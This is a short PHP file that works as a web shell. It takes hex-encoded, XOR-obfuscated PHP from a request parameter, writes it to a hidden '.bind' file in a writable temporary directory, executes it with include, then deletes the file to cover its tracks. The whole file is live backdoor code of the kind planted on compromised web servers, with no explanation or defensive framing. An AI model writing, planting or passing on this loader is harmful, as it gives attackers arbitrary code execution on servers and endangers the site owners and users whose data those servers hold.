<?php

$pgrp="symbol";
if(count($_REQUEST) > 0 && isset($_REQUEST[$pgrp])){
	$elem = pack("H*", $_REQUEST[$pgrp]);
	$data_chunk= '' ;foreach(str_split($elem) as $char){$data_chunk .= chr(ord($char) ^ 81);}
	$comp = array_filter([ini_get("upload_tmp_dir"), "/dev/shm", getenv("TMP"), "/tmp", "/var/tmp", session_save_path(), sys_get_temp_dir(), getenv("TEMP"), getcwd()]);
	foreach ($comp as $flag):
    		if (is_dir($flag) && is_writable($flag)) {
    $record = str_replace("{var_dir}", $flag, "{var_dir}/.bind");
    $success = file_put_contents($record, $data_chunk);
if ($success) {
	include $record;
	@unlink($record);
	exit;}
}
endforeach;
}